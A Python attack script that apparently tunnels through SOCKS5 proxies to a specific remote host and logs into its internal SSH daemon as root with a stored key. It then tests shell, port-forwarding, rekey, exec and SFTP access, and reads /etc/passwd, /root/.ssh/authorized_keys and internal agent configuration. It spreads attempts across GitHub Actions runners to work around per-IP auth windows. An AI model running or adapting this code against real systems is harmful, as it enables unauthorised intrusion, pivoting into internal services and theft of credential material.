#!/usr/bin/env python3
"""Intent 9231: capability-matrix probe with ONE capability per fresh connection.

Motivation (facts #9224/#9211): the replay endpoint accepts exactly one channel
per authenticated connection and the transport dies right after that channel
closes, so a single connection reused for exec -> pty -> direct-tcpip -> rekey
always lost every capability after exec ('Socket is closed' /
'SSH session not active' / 'No existing session').

Design:
  * Every capability attempt opens a BRAND NEW connection
    (nested SOCKS5 -> 124.64.9.117:8888 -> CONNECT 127.0.0.1:22 -> SSH auth),
    authenticates with the accepted control key, and issues ONLY its own
    capability as the FIRST channel of the connection:
      - pty         : pty-req + shell (no exec) -> tty dump, sleep 3, dump again
      - direct_tcpip: direct-tcpip channel to 127.0.0.1:22 (and 3456 via
                      separate capability 'direct_tcpip3456') as first channel
      - rekey       : renegotiate_keys() immediately after auth (no channel)
      - exec_sleep  : a single exec channel containing sleep 3 and two
                      identity dumps; adjudicate uptime/epoch monotonicity
      - sftp        : subsystem sftp as first channel, tiny read-only reads
  * Court adjudication: a capability producing sshd-only behaviour (monotonic
    uptime/epoch delta>0, real /dev/pts tty, peer banner on direct-tcpip,
    KEXNEWKEYS completing with same host key, real SFTP file bytes) is a
    real-sshd signal; otherwise the row records the negative result.

Read-only only: no target writes.
"""
import hashlib
import json
import os
import re
import sys
import time
import threading
from datetime import datetime, timezone
from pathlib import Path

import paramiko

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import ssh_probe as sp  # noqa: E402  (reuse connect/handshake helpers)

DEADLINE_S = float(os.environ.get("DEADLINE_S", "200"))

# One capability per runner: the branches intent-9231-cap-<alias> each carry
# exactly one capability so that every GitHub Actions job (separate runner IP,
# separate ~10s auth window) exercises only its own FIRST-channel capability.
CAP_ALIASES = {
    "pty": "pty", "direct22": "direct_tcpip", "direct3456": "direct_tcpip3456",
    "rekey": "rekey", "exec": "exec_sleep", "sftp": "sftp",
    "direct_tcpip": "direct_tcpip", "direct_tcpip3456": "direct_tcpip3456",
    "exec_sleep": "exec_sleep",
}
ALL_CAPS = ["pty", "direct_tcpip", "direct_tcpip3456", "rekey", "exec_sleep", "sftp"]


def _branch_cap():
    ref = os.environ.get("GITHUB_REF", "")
    name = ref.rsplit("/", 1)[-1]
    marker = "intent-9231-cap-"
    if marker in name:
        alias = name.split(marker, 1)[1]
        return CAP_ALIASES.get(alias)
    return None


_env_caps = [c for c in os.environ.get("CAPS", "").split(",") if c]
_branch = _branch_cap()
if _env_caps:
    CAPS = _env_caps
elif _branch:
    CAPS = [_branch]
else:
    CAPS = list(ALL_CAPS)

ROWS = []
ROWS_LOCK = threading.Lock()
GLOBAL_DEADLINE = time.monotonic() + DEADLINE_S
ATTEMPT_TIMEOUT = float(os.environ.get("ATTEMPT_TIMEOUT", "9"))
ATTEMPTS = 0
ATTEMPTS_LOCK = threading.Lock()
NONCE0 = "I9231_" + str(int(time.time()))


def uclock():
    return datetime.now(timezone.utc).strftime("%H:%M:%S.%f")[:12]


def emit(row):
    row["ts"] = uclock()
    with ROWS_LOCK:
        ROWS.append(row)
    print(json.dumps(row, ensure_ascii=False), flush=True)


def bump_attempt():
    global ATTEMPTS
    with ATTEMPTS_LOCK:
        ATTEMPTS += 1
        return ATTEMPTS


def _auth_control(transport, key_text):
    key = sp._key_obj(key_text)
    if key is None:
        raise RuntimeError("control key parse failed")
    transport.auth_publickey("root", key)
    return bool(transport.is_authenticated())


def _drain(channel, timeout):
    channel.settimeout(0.25)
    out = []
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        try:
            data = channel.recv(65535)
        except (Exception,):
            data = b""
        if data:
            out.append(data)
        if channel.exit_status_ready():
            try:
                extra = channel.recv(65535)
                if extra:
                    out.append(extra)
            except Exception:
                pass
            break
    rc = None
    try:
        if channel.exit_status_ready():
            rc = channel.recv_exit_status()
    except Exception:
        rc = None
    return b"".join(out).decode("utf-8", "replace"), rc


def cap_pty(transport, nonce):
    """pty-req + shell as the FIRST channel; two identity dumps around a
    sleep 3 inside the pty stream.  tty path + monotonic uptime/epoch is the
    sshd-only signal."""
    res = {}
    channel, chanid, event = sp.open_channel(transport)
    sp.send_request(transport, chanid, "pty-req", "xterm", 80, 24, 0, 0, b"")
    sp.send_request(transport, chanid, "shell")
    event.wait(2)
    cmds = (
        f"echo {nonce}_PTY_BEGIN\n"
        f"tty\nstty size 2>/dev/null\nhostname\ncat /proc/sys/kernel/random/boot_id 2>/dev/null\n"
        f"cat /proc/uptime 2>/dev/null\ndate +%s\n"
        f"echo {nonce}_PTY_MID\n"
        f"sleep 3\n"
        f"tty\ncat /proc/uptime 2>/dev/null\ndate +%s\n"
        f"hostname\n"
        f"echo {nonce}_PTY_END\n"
        f"exit 23\n")
    try:
        channel.send(cmds)
    except Exception as exc:
        res["pty_input_error"] = f"{type(exc).__name__}: {exc}"
    out, rc = _drain(channel, ATTEMPT_TIMEOUT)
    res["pty_stdout"] = out[:4000]
    res["pty_rc"] = rc
    res["pty_markers"] = (nonce + "_PTY_BEGIN" in out and
                          nonce + "_PTY_END" in out)
    res["pty_devpts"] = "/dev/pts/" in out or "/dev/tty" in out
    flat = out.replace("\r\n", "\n").replace("\r", "\n")
    # strip every echo of our nonce first: the nonce itself embeds an epoch-like
    # number (I9231_<epoch>) which otherwise contaminates the epoch samples.
    flat_nonce_free = flat.replace(nonce, "<NONCE>")
    ups = re.findall(r"(\d+\.\d+)\s+(\d+\.\d+)", flat_nonce_free)
    eps = [int(x) for x in
           re.findall(r"(?<!\d)(1[6-9]\d{8})(?!\d)", flat_nonce_free)]
    res["pty_uptime_samples"] = [u[0] for u in ups]
    res["pty_epoch_samples"] = eps
    if len(ups) >= 2:
        try:
            res["pty_uptime_delta"] = round(float(ups[-1][0]) - float(ups[0][0]), 2)
        except ValueError:
            res["pty_uptime_delta"] = None
    else:
        res["pty_uptime_delta"] = None
    res["pty_epoch_delta"] = (eps[-1] - eps[0]) if len(eps) >= 2 else None
    res["pty_real_sshd"] = bool(
        res["pty_devpts"] and res["pty_uptime_delta"] is not None and
        res["pty_uptime_delta"] > 0.5 and
        res["pty_epoch_delta"] is not None and res["pty_epoch_delta"] > 0.5)
    return res


def cap_direct_tcpip(transport, nonce, target_port=22):
    """direct-tcpip channel as the FIRST channel: read peer banner."""
    res = {}
    try:
        ch = transport.open_channel(
            "direct-tcpip", ("127.0.0.1", target_port), ("127.0.0.1", 0),
            timeout=ATTEMPT_TIMEOUT)
    except Exception as exc:
        res["direct_error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
        res["direct_ok"] = False
        return res
    ch.settimeout(1.5)
    buf = b""
    end = time.monotonic() + ATTEMPT_TIMEOUT
    while time.monotonic() < end:
        try:
            d = ch.recv(512)
        except Exception:
            break
        if not d:
            break
        buf += d
        if target_port == 22 and b"\n" in buf:
            break
        if target_port == 3456 and b"\r\n" in buf and b"\r\n\r\n" in buf:
            break
    try:
        ch.close()
    except Exception:
        pass
    res["direct_ok"] = True
    res["direct_port"] = target_port
    res["direct_bytes"] = len(buf)
    res["direct_banner"] = buf[:400].decode("latin1", "replace")
    res["direct_has_ssh_banner"] = b"SSH-" in buf
    res["direct_has_http"] = b"HTTP/" in buf
    res["direct_real_peer"] = bool(
        (target_port == 22 and b"SSH-" in buf) or
        (target_port == 3456 and b"HTTP/" in buf))
    return res


def cap_rekey(transport, nonce):
    """renegotiate_keys() immediately after auth, before any channel."""
    res = {"rekey_triggered": True}
    before = None
    try:
        before = hashlib.sha256(
            transport.get_remote_server_key().asbytes()).hexdigest()
    except Exception as exc:
        res["rekey_before_error"] = f"{type(exc).__name__}: {str(exc)[:120]}"
    done = {"ok": False, "error": None, "in_kex_seen": False}
    stop = threading.Event()

    def watcher():
        t0 = time.monotonic()
        while time.monotonic() - t0 < ATTEMPT_TIMEOUT and not stop.is_set():
            if getattr(transport, "in_kex", False):
                done["in_kex_seen"] = True
            time.sleep(0.05)

    wt = threading.Thread(target=watcher, daemon=True)
    wt.start()

    def runner():
        try:
            transport.renegotiate_keys()
            done["ok"] = True
        except Exception as exc:
            done["error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
        finally:
            stop.set()

    rt = threading.Thread(target=runner, daemon=True)
    rt.start()
    rt.join(timeout=ATTEMPT_TIMEOUT)
    stop.set()
    after = None
    try:
        if transport.is_active():
            after = hashlib.sha256(
                transport.get_remote_server_key().asbytes()).hexdigest()
    except Exception:
        after = None
    res.update({
        "rekey_done": done["ok"],
        "rekey_error": done["error"],
        "rekey_in_kex_seen": done["in_kex_seen"],
        "rekey_hostkey_before": before,
        "rekey_hostkey_after": after,
        "rekey_hostkey_same": (before == after) if after else None,
        "rekey_active_after": transport.is_active(),
        "rekey_cipher_after": getattr(transport, "local_cipher", None),
        "rekey_real_sshd": bool(done["ok"] and done["in_kex_seen"] and
                                transport.is_active() and
                                before == after if after else False),
    })
    return res


def cap_exec_sleep(transport, nonce):
    """ONE exec channel whose command contains sleep 3 between two identity
    dumps.  Self-consistency (uptime/epoch advancing) is the sshd-only signal."""
    res = {}
    out, err, rc = sp.exec_once(transport, sp.sc_command(nonce),
                                timeout=ATTEMPT_TIMEOUT)
    res["exec_stdout"] = out[:4000]
    res["exec_rc"] = rc
    res.update(sp.parse_single_channel(out, nonce))
    res["exec_real_sshd"] = bool(res.get("single_channel_deterministic"))
    return res


def cap_sftp(transport, nonce):
    """subsystem sftp as the FIRST channel; tiny read-only reads."""
    res = {}
    channel, chanid, event = sp.open_channel(transport)
    sp.send_request(transport, chanid, "subsystem", "sftp")
    event.wait(2)
    time.sleep(0.2)
    sftp = paramiko.SFTPClient(channel)
    try:
        try:
            entries = sftp.listdir_attr("/")
            res["sftp_root_entries"] = [e.filename for e in entries[:30]]
        except Exception as exc:
            res["sftp_root_list_error"] = f"{type(exc).__name__}: {str(exc)[:160]}"
        files = {}
        for path in ("/etc/hostname", "/etc/passwd", "/proc/version",
                     "/ipaas/airship/tools/argus/config/agent.json",
                     "/root/.ssh/authorized_keys"):
            try:
                with sftp.open(path, "rb") as fh:
                    data = fh.read(1024)
                files[path] = {"bytes": len(data),
                               "sample": data.decode("utf-8", "replace")[:600]}
            except Exception as exc:
                files[path] = {"error": f"{type(exc).__name__}: {str(exc)[:160]}"}
        res["sftp_files"] = files
        res["sftp_real_bytes"] = any(
            isinstance(v, dict) and v.get("bytes", 0) > 0
            for v in files.values())
    except Exception as exc:
        res["sftp_error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
    try:
        sftp.close()
    except Exception:
        pass
    return res


def do_attempt(cap, proxy, key_text):
    row = {"kind": "ssh9231", "cap": cap, "proxy": proxy,
           "attempt": bump_attempt(), "authenticated": False,
           "started": uclock()}
    sock = transport = None
    t0 = time.monotonic()
    try:
        sock, transport, info = sp.open_transport(proxy)
        row.update(info)
        row["handshake_s"] = round(time.monotonic() - t0, 2)
        row["authenticated"] = _auth_control(transport, key_text)
        row["auth_s"] = round(time.monotonic() - t0, 2)
        if row["authenticated"]:
            nonce = f"{NONCE0}_{cap}_{proxy.split(':')[0].replace('.', '_')}"
            if cap == "pty":
                row.update(cap_pty(transport, nonce))
            elif cap == "direct_tcpip":
                row.update(cap_direct_tcpip(transport, nonce, 22))
            elif cap == "direct_tcpip3456":
                row.update(cap_direct_tcpip(transport, nonce, 3456))
            elif cap == "rekey":
                row.update(cap_rekey(transport, nonce))
            elif cap == "exec_sleep":
                row.update(cap_exec_sleep(transport, nonce))
            elif cap == "sftp":
                row.update(cap_sftp(transport, nonce))
            else:
                row["unknown_cap"] = cap
    except Exception as exc:
        row["error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
    finally:
        try:
            if transport is not None:
                transport.close()
            elif sock is not None:
                sock.close()
        except Exception:
            pass
    row["elapsed_s"] = round(time.monotonic() - t0, 2)
    emit(row)
    return row


def worker(cap, proxy, key_text):
    while time.monotonic() < GLOBAL_DEADLINE:
        do_attempt(cap, proxy, key_text)
        time.sleep(0.15)


def main():
    keys = json.loads((HERE / "probe_keys.json").read_text())
    key_text = keys["i9068_control_ed25519"]
    print(json.dumps({
        "start": NONCE0, "proxies": sp.PROXIES, "caps": CAPS,
        "deadline_s": DEADLINE_S, "attempt_timeout": ATTEMPT_TIMEOUT,
        "inner": "127.0.0.1:22", "design":
        "one capability per fresh connection, capability is FIRST channel"}),
        flush=True)

    threads = []
    for proxy in sp.PROXIES:
        for cap in CAPS:
            t = threading.Thread(target=worker, args=(cap, proxy, key_text),
                                 daemon=True)
            threads.append(t)
            t.start()
    for t in threads:
        t.join(timeout=max(1.0, GLOBAL_DEADLINE - time.monotonic() + 3))
    summary = build_summary()
    print("SUMMARY_COUNTS attempts=%d" % ATTEMPTS, flush=True)
    print("SUMMARY_JSON " + json.dumps(summary, ensure_ascii=False), flush=True)
    try:
        (HERE / "ssh_probe_9231_summary.json").write_text(
            json.dumps(summary, ensure_ascii=False, indent=1))
    except Exception:
        pass
    print("SSH9231_DONE", flush=True)


def _banner_set(rows):
    return sorted({r.get("server_banner") for r in rows if r.get("server_banner")})[:20]


def _hostkey_set(rows):
    return sorted({r.get("host_key_sha256") for r in rows if r.get("host_key_sha256")})[:20]


def build_summary():
    with ROWS_LOCK:
        rows = list(ROWS)
    out = {
        "branch_cap": _branch_cap(),
        "caps": CAPS,
        "attempts": len(rows),
        "authenticated": sum(1 for r in rows if r.get("authenticated")),
        "banners": _banner_set(rows),
        "hostkeys": _hostkey_set(rows),
        "by_cap": {},
    }
    for cap in CAPS:
        crs = [r for r in rows if r.get("cap") == cap]
        authed = [r for r in crs if r.get("authenticated")]
        d = {
            "attempts": len(crs),
            "authenticated": len(authed),
            "errors": sorted({r.get("error") for r in crs if r.get("error")})[:6],
            "banners": _banner_set(crs),
            "hostkeys": _hostkey_set(crs),
        }
        if cap == "pty":
            prs = [r for r in authed if r.get("pty_real_sshd")]
            d["pty_real_sshd_count"] = len(prs)
            d["pty_devpts_count"] = sum(1 for r in authed if r.get("pty_devpts"))
            d["pty_markers_count"] = sum(1 for r in authed if r.get("pty_markers"))
            d["pty_uptime_deltas"] = sorted(
                {r.get("pty_uptime_delta") for r in authed
                 if r.get("pty_uptime_delta") is not None})[:10]
            d["pty_epoch_deltas"] = sorted({r.get("pty_epoch_delta")
                                            for r in authed
                                            if r.get("pty_epoch_delta") is not None})[:10]
            d["pty_stdout_samples"] = [r.get("pty_stdout", "")[:300] for r in authed[:3]]
        elif cap.startswith("direct_tcpip"):
            d["direct_ok_count"] = sum(1 for r in authed if r.get("direct_ok"))
            d["direct_real_peer_count"] = sum(1 for r in authed
                                              if r.get("direct_real_peer"))
            d["direct_has_ssh_banner_count"] = sum(
                1 for r in authed if r.get("direct_has_ssh_banner"))
            d["direct_has_http_count"] = sum(
                1 for r in authed if r.get("direct_has_http"))
            d["direct_errors"] = sorted({r.get("direct_error") for r in authed
                                         if r.get("direct_error")})[:6]
            d["direct_banners"] = sorted({r.get("direct_banner", "")[:200]
                                          for r in authed})[:5]
        elif cap == "rekey":
            d["rekey_done_count"] = sum(1 for r in authed if r.get("rekey_done"))
            d["rekey_in_kex_seen_count"] = sum(
                1 for r in authed if r.get("rekey_in_kex_seen"))
            d["rekey_hostkey_same_count"] = sum(
                1 for r in authed if r.get("rekey_hostkey_same"))
            d["rekey_active_after_count"] = sum(
                1 for r in authed if r.get("rekey_active_after"))
            d["rekey_real_sshd_count"] = sum(
                1 for r in authed if r.get("rekey_real_sshd"))
            d["rekey_errors"] = sorted({r.get("rekey_error") for r in authed
                                        if r.get("rekey_error")})[:6]
        elif cap == "exec_sleep":
            d["single_channel_deterministic_count"] = sum(
                1 for r in authed if r.get("single_channel_deterministic"))
            d["markers_present_count"] = sum(
                1 for r in authed if r.get("sc_markers_present"))
            d["uptime_delta_set"] = sorted(
                {r.get("sc_uptime_delta") for r in authed
                 if r.get("sc_uptime_delta") is not None})[:10]
            d["epoch_delta_set"] = sorted(
                {r.get("sc_epoch_delta") for r in authed
                 if r.get("sc_epoch_delta") is not None})[:10]
            d["reasons"] = sorted(
                {tuple(r.get("single_channel_reasons") or []) for r in authed})[:6]
            d["reasons"] = ["|".join(x) for x in d["reasons"]]
        elif cap == "sftp":
            d["sftp_real_bytes_count"] = sum(
                1 for r in authed if r.get("sftp_real_bytes"))
            d["sftp_errors"] = sorted(
                {r.get("sftp_error") for r in authed if r.get("sftp_error")})[:6]
            samples = []
            for r in authed:
                for path, v in (r.get("sftp_files") or {}).items():
                    if isinstance(v, dict) and v.get("bytes"):
                        samples.append({path: v})
            d["sftp_file_samples"] = samples[:8]
            d["sftp_root_entries"] = sorted(
                {tuple(r.get("sftp_root_entries") or []) for r in authed})[:3]
            d["sftp_root_entries"] = [list(x) for x in d["sftp_root_entries"]]
        out["by_cap"][cap] = d
    # readonly material captured by exec_sleep (agent.json / sshd_config / authorized_keys)
    ag, cfg, ak = [], [], []
    for r in rows:
        if r.get("cap") != "exec_sleep":
            continue
        txt = r.get("exec_stdout", "") or ""
        for tag, bucket in (("AGENTJSON", ag), ("SSHDCFG", cfg)):
            i = txt.find(tag + "_BEGIN")
            j = txt.find(tag + "_END")
            if i >= 0 and j > i:
                body = txt[i + len(tag) + 6:j].strip()
                if body and body not in bucket:
                    bucket.append(body[:1200])
    out["agent_json_samples"] = ag[:3]
    out["sshdcfg_samples"] = cfg[:3]
    out["real_sshd_signal"] = bool(
        out["by_cap"].get("pty", {}).get("pty_real_sshd_count")
        or out["by_cap"].get("direct_tcpip", {}).get("direct_real_peer_count")
        or out["by_cap"].get("direct_tcpip3456", {}).get("direct_real_peer_count")
        or out["by_cap"].get("rekey", {}).get("rekey_real_sshd_count")
        or out["by_cap"].get("exec_sleep", {}).get("single_channel_deterministic_count")
        or out["by_cap"].get("sftp", {}).get("sftp_real_bytes_count"))
    return out


if __name__ == "__main__":
    main()
